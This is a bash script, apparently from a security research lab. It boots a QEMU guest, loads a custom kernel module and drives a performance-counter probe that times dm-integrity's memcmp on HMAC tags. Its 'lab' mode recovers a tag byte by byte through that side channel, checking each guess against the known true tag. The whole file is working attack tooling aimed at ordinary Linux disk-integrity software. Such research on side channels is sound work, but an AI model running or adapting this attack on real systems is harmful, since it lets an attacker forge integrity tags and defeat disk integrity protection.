#!/bin/bash
set +e
ROOT=$(cd "$(dirname "$0")/.." && pwd); cd "$ROOT" || exit 1

SM="$ROOT/build/guest/System.map"
VMLINUX="$ROOT/build/guest/vmlinux"
PBFILE="$ROOT/build/guest/phys_base"
KMAP=0xffffffff80000000
QEMU_SSH_PORT="${QEMU_SSH_PORT:-2222}"
_sym_va(){ awk -v s="$1" '$3==s{print $1; exit}' "$SM"; }
_va2gfn(){ printf '0x%x' $(( (0x$1 - KMAP + PB) >> 12 )); }
_derive_gfns(){
    [ -r "$SM" ] || return 1
    PB=$(tr -dc '0-9a-fx' < "$PBFILE" 2>/dev/null); PB=${PB:-0x800000}
    local text etext estart eend dm mc ret
    text=$(_sym_va _text);              [ -n "$text" ] || return 1
    etext=$(_sym_va _etext);            [ -n "$etext" ] || return 1
    dm=$(_sym_va dm_integrity_rw_tag);  [ -n "$dm" ] || return 1
    mc=$(_sym_va npfsm_memcmp); [ -n "$mc" ] || mc=$(_sym_va memcmp)
    [ -n "$mc" ] || return 1; MSYM=$(awk -v a="0x$mc" '$1==a{print $3;exit}' "$SM")
    estart=$(_sym_va __entry_text_start); eend=$(_sym_va __irqentry_text_end)
    RBASE_D=$(_va2gfn "$text")
    RCOUNT_D=$(printf '0x%x' $(( $(( $(_va2gfn "$etext") )) - $(( $(_va2gfn "$text") )) + 1 )))
    BETA_D=$(_va2gfn "$mc")
    if [ -n "$estart" ] && [ -n "$eend" ]; then
        EBASE_D=$(_va2gfn "$estart")
        ECOUNT_D=$(( $(( $(_va2gfn "$eend") )) - $(( $(_va2gfn "$estart") )) + 1 ))
    else EBASE_D=0x1800; ECOUNT_D=2; fi
    ret=""
    if [ -r "$VMLINUX" ] && command -v objdump >/dev/null 2>&1; then
        ret=$(objdump -d "$VMLINUX" --start-address="0x$dm" --stop-address=$((0x$dm + 0x8000)) 2>/dev/null \
              | awk -v s="<${MSYM:-memcmp}>" 'index($0,"call")&&index($0,s){g=1;next} g{gsub(/:/,"",$1);print $1;exit}')
    fi
    [ -n "$ret" ] && ALPHA_D=$(_va2gfn "$ret") || ALPHA_D=$(_va2gfn "$dm")
    return 0
}
if _derive_gfns; then
    ALPHA="${ALPHA:-$ALPHA_D}"; BETA="${BETA:-$BETA_D}"
    RBASE="${RBASE:-$RBASE_D}"; RCOUNT="${RCOUNT:-$RCOUNT_D}"
    EBASE="${EBASE:-$EBASE_D}"; ECOUNT="${ECOUNT:-$ECOUNT_D}"
    echo "tagprobe: gfns alpha=$ALPHA beta=$BETA R=[$RBASE,+$RCOUNT) entry=[$EBASE,+$ECOUNT) phys_base=$PB (derived from build/guest)" >&2
else
    ALPHA="${ALPHA:-0x264f}"; BETA="${BETA:-0x2a89}"
    RBASE="${RBASE:-0x1800}"; RCOUNT="${RCOUNT:-0x12b1}"
    EBASE="${EBASE:-0x1800}"; ECOUNT="${ECOUNT:-2}"
    echo "tagprobe: WARNING no build/guest/System.map -> using fallback GFNs (may be stale)" >&2
fi
BASE="$ROOT/build/vm/dmint.raw"
EXP="$ROOT/build/vm/dmint_exp.raw"
PROBE="$ROOT/userland/pmc_probe"
KEY=123456 KEYSIZE=6
read -r TAGBASE _TAGBYTES < <(python3 -c "
import sys; sys.path.insert(0, '$ROOT/../../common'); import lab
g = lab.layout(lab.read_superblock('$BASE')); print(g['initial'] * 512, g['tag'])" 2>/dev/null)
TAGBASE=${TAGBASE:-$((0x81000))}; TAGSIZE=16
PROBE_ARGS="--alpha $ALPHA --beta $BETA --r-base $RBASE --r-count $RCOUNT \
--entry-base $EBASE --entry-count $ECOUNT --expected-ord 0 --release --match-clean \
--a-first --no-entry-np --max-events 200000 --quiet"
PROFILE_ARGS="--alpha $ALPHA --beta $BETA --r-base $RBASE --r-count $RCOUNT \
--entry-base $EBASE --entry-count $ECOUNT --a-first --no-entry-np --max-events 200000 --quiet"

die(){ echo "tagprobe: $*" >&2; exit 1; }
QEMU=""
find_qemu(){
    local pid
    QEMU=""
    for pid in $(pgrep -f '[q]emu-system-x86_64' 2>/dev/null); do
        [ -r "/proc/$pid/cmdline" ] && tr '\0' ' ' <"/proc/$pid/cmdline" 2>/dev/null | grep -qF -- "hostfwd=tcp::${QEMU_SSH_PORT}-:22" && { QEMU=$pid; return 0; }
    done
    return 1
}
kill_guest(){ tools/run.sh guest-stop >/dev/null 2>&1; sudo pkill -9 -f "[q]emu-system-x86_64.*hostfwd=tcp::${QEMU_SSH_PORT}-:22" 2>/dev/null; sleep 2; }

boot_guest(){
    kill_guest
    QEMU_CPUS=1 EXTRA_DRIVE="file=${EXP},if=virtio,format=raw" \
        nohup tools/run.sh guest >/tmp/tagprobe_qemu.out 2>&1 &
    sleep 4
    find_qemu || die "guest did not start (see /tmp/tagprobe_qemu.out)"
    local i; for i in $(seq 1 70); do tools/run.sh ssh true >/dev/null 2>&1 && break; sleep 3; done
    echo "booted qemu=$QEMU"
}
open_dmint(){
    tools/run.sh ssh 'D=$(lsblk -dnro NAME,SIZE|awk "\$2==\"64M\"{print \"/dev/\"\$1;exit}"); printf '"$KEY"' > /key; integritysetup open "$D" int0 --integrity hmac-sha256 --integrity-key-file /key --integrity-key-size '"$KEYSIZE"' >/dev/null 2>&1 && echo openOK || echo openFAIL' 2>&1 | sed 's/^/[guest] /'
}
reopen_dmint(){
    tools/run.sh ssh 'integritysetup close int0 2>/dev/null; D=$(lsblk -dnro NAME,SIZE|awk "\$2==\"64M\"{print \"/dev/\"\$1;exit}"); integritysetup open "$D" int0 --integrity hmac-sha256 --integrity-key-file /key --integrity-key-size '"$KEYSIZE"' >/dev/null 2>&1' >/dev/null 2>&1
}
read_sector(){ tools/run.sh ssh "echo 1 > /proc/sys/vm/drop_caches; dd if=/dev/mapper/int0 bs=512 count=1 skip=$1 2>/dev/null; echo done" >/dev/null 2>&1; }
read_sector_iso(){
    tools/run.sh ssh "blockdev --setra 0 /dev/mapper/int0 /dev/vdb 2>/dev/null; echo 3 > /proc/sys/vm/drop_caches; dd if=/dev/mapper/int0 bs=512 count=1 skip=${1:-0} 2>/dev/null; echo done" >/dev/null 2>&1; }

write_tag(){
    local off=$((TAGBASE + $1 * TAGSIZE))
    python3 - "$EXP" "$BASE" "$off" "$TAGSIZE" "${PREFIX:-}" "${CORRECT_PREFIX:-}" <<'PY' || exit 1
import os,sys
exp,base,off,tsz = sys.argv[1],sys.argv[2],int(sys.argv[3]),int(sys.argv[4])
pfx,cpx = sys.argv[5],sys.argv[6]
with open(base,'rb') as b: b.seek(off); true=bytearray(b.read(tsz)); tag=bytearray(true)
if cpx!='':
    n=int(cpx,0)
    if not (0<=n<tsz): sys.exit("correct-prefix must be 0..%d"%(tsz-1))
    tag[n]^=0xff
elif pfx!='':
    pb=[int(x,16)&0xff for x in pfx.replace(',',' ').split()]
    if len(pb)>tsz: sys.exit("prefix is %d bytes, max %d"%(len(pb),tsz))
    for i,v in enumerate(pb): tag[i]=v
    if os.environ.get('TAGPROBE_COMPLEMENT')=='1':
        for i in range(len(pb),tsz): tag[i]=true[i]^0xff
else:
    sys.exit("need --prefix or --correct-prefix")
with open(exp,'r+b') as f: f.seek(off); f.write(bytes(tag)); f.flush(); os.fsync(f.fileno())
print("wrote tag = "+tag.hex(),file=sys.stderr)
PY
    sync
}

measure(){
    find_qemu || die "no running guest (run 'tagprobe.sh start' first)"
    local tmp; tmp=$(mktemp /tmp/tagprobe.XXXXXX)
    sudo nohup "$PROBE" --pid "$QEMU" $PROBE_ARGS >"$tmp" 2>&1 &
    sleep 1
    if [ "${TAGPROBE_NORA:-0}" = 1 ]; then read_sector_iso "$SECTOR"; else read_sector "$SECTOR"; fi
    local j; for j in $(seq 1 8); do pgrep -f '[p]mc_probe' >/dev/null || break; sleep 1; done
    sudo pkill -TERM -f '[p]mc_probe' 2>/dev/null; sleep 1
    local hit; hit=$(grep -aE '\[hit\]' "$tmp" | head -1)
    if [ -n "$hit" ]; then grep -oE 'pmc=[0-9]+ (CLEAN|dirty)' <<<"$hit"
    else echo "no-hit"; sed 's/^/  /' "$tmp" >&2; fi
    rm -f "$tmp"
}

_kill_probe(){
    pgrep -f '[p]mc_probe' >/dev/null 2>&1 || return 0
    sudo pkill -TERM -f '[p]mc_probe' 2>/dev/null
    local w; for w in $(seq 1 30); do pgrep -f '[p]mc_probe' >/dev/null || return 0; sleep 0.5; done
    echo "tagprobe: WARNING pmc_probe did not exit after SIGTERM" >&2
}

measure_min(){
    find_qemu || die "no running guest (run 'tagprobe.sh start' first)"
    local m attempt tmp
    for attempt in 1 2 3; do
        _kill_probe
        tmp=$(mktemp /tmp/tagprobe.XXXXXX)
        sudo nohup "$PROBE" --pid "$QEMU" $PROFILE_ARGS >"$tmp" 2>&1 &
        sleep 1
        read_sector_iso "$SECTOR"
        sleep 1
        _kill_probe
        m=$(grep -aoE 'CLEAN memcmp: min=[0-9]+' "$tmp" | grep -oE '[0-9]+' | head -1)
        rm -f "$tmp"
        [ -n "$m" ] && { echo "$m"; return; }
    done
    echo -1
}

SECTOR=0 MODE=reopen PREFIX="" CORRECT_PREFIX=""
parse_opts(){
    while [ $# -gt 0 ]; do case "$1" in
        --prefix)         PREFIX="$2"; shift 2;;
        --correct-prefix) CORRECT_PREFIX="$2"; shift 2;;
        --sector)         SECTOR="$2"; shift 2;;
        --mode)           MODE="$2"; shift 2;;
        *) die "unknown option: $1";;
    esac; done
    [ -n "$PREFIX" ] || [ -n "$CORRECT_PREFIX" ] || die "supply --prefix H,H,.. or --correct-prefix N"
    [ -n "$PREFIX" ] && [ -n "$CORRECT_PREFIX" ] && die "--prefix and --correct-prefix are mutually exclusive"
}

do_probe(){
    parse_opts "$@"
    [ -f "$EXP" ] || die "no working image; run 'tagprobe.sh start' first"
    write_tag "$SECTOR"
    case "$MODE" in
        reopen) reopen_dmint;;
        naive)  : ;;
        *)      die "probe --mode must be reopen|naive (reboot is 'run' only)";;
    esac
    printf 'sector=%s mode=%s -> ' "$SECTOR" "$MODE"; measure
}

boot_clean(){
    [ -f "$BASE" ] || die "missing baseline $BASE (build.sh dm-int)"
    cp -f "$BASE" "$EXP" || die "cannot copy baseline"
    sudo rmmod npfsm 2>/dev/null; sudo insmod "$ROOT/modules/npfsm/npfsm.ko" || die "insmod failed"
    boot_guest; open_dmint
}

do_profile(){
    boot_clean
    local tmp; tmp=$(mktemp /tmp/tagprobe.XXXXXX)
    reopen_dmint
    sudo nohup "$PROBE" --pid "$QEMU" $PROFILE_ARGS >"$tmp" 2>&1 &
    sleep 1
    local k; for k in 1 2 3; do reopen_dmint; read_sector 0; sleep 1; done
    sleep 3
    sudo pkill -TERM -f '[p]mc_probe' 2>/dev/null
    for k in $(seq 1 12); do pgrep -f '[p]mc_probe' >/dev/null || break; sleep 1; done
    echo "=== PROFILE: clean memcmp instruction count (read the MODE, not the mean) ==="
    grep -aE 'hops=|CLEAN memcmp|clean-hop EXACT' "$tmp" || echo "(no hops captured)"
    rm -f "$tmp"
}

do_lab(){
    local Nmax="${1:-16}" K="${2:-4}"
    [[ "$Nmax" =~ ^[0-9]+$ ]] && [ "$Nmax" -ge 1 ] && [ "$Nmax" -le 16 ] || die "lab: N must be 1..16 (got '$Nmax')"
    [[ "$K" =~ ^[0-9]+$ ]] && [ "$K" -ge 2 ] && [ "$K" -le 9 ] || die "lab: K must be 2..9 (got '$K')"
    boot_clean
    SECTOR=0; CORRECT_PREFIX=""
    export TAGPROBE_NORA=1
    echo "=== lab(N=$Nmax, K=$K): byte-by-byte tag recovery via the memcmp side channel ==="
    echo "    per position: K candidate bytes (1 correct); the rest of the tag never matches."
    echo "    The correct byte extends the matching prefix by one: most retired instructions"
    echo "    (one more byte-tail iteration), except at the 8th byte of a word where the tail"
    echo "    collapses and the correct byte is the fastest (the period-8 rule of the paper)."
    export TAGPROBE_COMPLEMENT=1
    local recovered="" pos j c true_byte best bestbyte m line cidx ok=1
    for ((pos=0; pos<Nmax; pos++)); do
        true_byte=$(python3 -c "f=open('$BASE','rb');f.seek($TAGBASE+$pos);print(f.read(1)[0])")
        cidx=$((pos % K)); best=""; bestbyte=-1; m=1; line=""
        for ((j=0; j<K; j++)); do
            if [ "$j" -eq "$cidx" ]; then c=$true_byte; else c=$(( (true_byte ^ m) & 255 )); m=$((m*2)); fi
            PREFIX="${recovered:+$recovered,}$(printf '0x%02x' "$c")"
            write_tag 0 >/dev/null 2>&1
            reopen_dmint
            local p; p=$(measure_min); [ -z "$p" ] && p=-1
            line="$line $(printf '0x%02x=%s' "$c" "$p")"
            if [ -z "$best" ] || { [ $((pos % 8)) -ne 7 ] && [ "$p" -gt "$best" ]; } \
               || { [ $((pos % 8)) -eq 7 ] && [ "$p" -lt "$best" ]; }; then best=$p; bestbyte=$c; fi
        done
        local mark="OK"
        [ "$bestbyte" -ne "$true_byte" ] && { mark="WRONG (true=$(printf 0x%02x "$true_byte"))"; ok=0; }
        printf 'pos %2d: [%s ] -> recovered byte = 0x%02x (pmc=%s) %s\n' \
               "$pos" "$line" "$bestbyte" "$best" "$mark"
        recovered="${recovered:+$recovered,}$(printf '0x%02x' "$bestbyte")"
    done
    echo "recovered tag prefix = $recovered"
    if [ "$ok" -eq 1 ]; then
        echo "RESULT: all $Nmax bytes identified correctly via the pmc side channel -> the tool"
        echo "        distinguishes the right candidate for an ARBITRARY tag value/position."
    else
        echo "RESULT: some positions misidentified (see WRONG above)."
    fi
}

case "${1:-}" in
  start)
    shift
    [ -f "$BASE" ] || die "missing baseline $BASE (build.sh dm-int)"
    cp -f "$BASE" "$EXP" || die "cannot copy baseline"
    sudo rmmod npfsm 2>/dev/null
    sudo insmod "$ROOT/modules/npfsm/npfsm.ko" || die "insmod npfsm failed"
    boot_guest
    open_dmint
    echo "guest up (qemu=$QEMU). Now: tools/tagprobe.sh probe --prefix ... | --correct-prefix N"
    ;;
  probe)
    shift; do_probe "$@"
    ;;
  baseline)
    shift; SECTOR=0; [ "${1:-}" = "--sector" ] && SECTOR="$2"
    [ -f "$BASE" ] || die "missing baseline $BASE"
    off=$((TAGBASE + SECTOR*TAGSIZE))
    python3 -c "f=open('$BASE','rb');f.seek($off);print('correct tag sector $SECTOR = '+f.read($TAGSIZE).hex())"
    ;;
  stop)
    kill_guest; sudo rmmod npfsm 2>/dev/null; echo "stopped"
    ;;
  profile)
    shift
    trap 'kill_guest; sudo rmmod npfsm 2>/dev/null' EXIT
    do_profile
    ;;
  lab)
    shift
    trap 'kill_guest; sudo rmmod npfsm 2>/dev/null' EXIT
    do_lab "$@"
    ;;
  run)
    shift; parse_opts "$@"
    [ -f "$BASE" ] || die "missing baseline $BASE (build.sh dm-int)"
    trap 'kill_guest; sudo rmmod npfsm 2>/dev/null' EXIT
    cp -f "$BASE" "$EXP" || die "cannot copy baseline"
    sudo rmmod npfsm 2>/dev/null; sudo insmod "$ROOT/modules/npfsm/npfsm.ko" || die "insmod failed"
    if [ "$MODE" = reboot ]; then write_tag "$SECTOR"; fi
    boot_guest; open_dmint
    if [ "$MODE" != reboot ]; then
        write_tag "$SECTOR"
        [ "$MODE" = reopen ] && reopen_dmint
    fi
    printf 'sector=%s mode=%s -> ' "$SECTOR" "$MODE"; measure
    ;;
  *)
    cat <<'EOF'
Usage: tagprobe.sh <cmd> [opts]
  start                        insmod npfsm, boot guest, open dm-integrity
  probe    [--sector S] [--mode reopen|naive] (--prefix H,.. | --correct-prefix N)
  baseline [--sector S]        print the correct tag for a sector
  profile                      self-contained: histogram the memcmp timing hop
  lab      [opts]              self-contained: recover the tag byte-by-byte
  run      [--sector S] [--mode reboot|reopen|naive]   one-shot apply + measure
  stop                         kill guest, rmmod npfsm
EOF
    exit 1
    ;;
esac
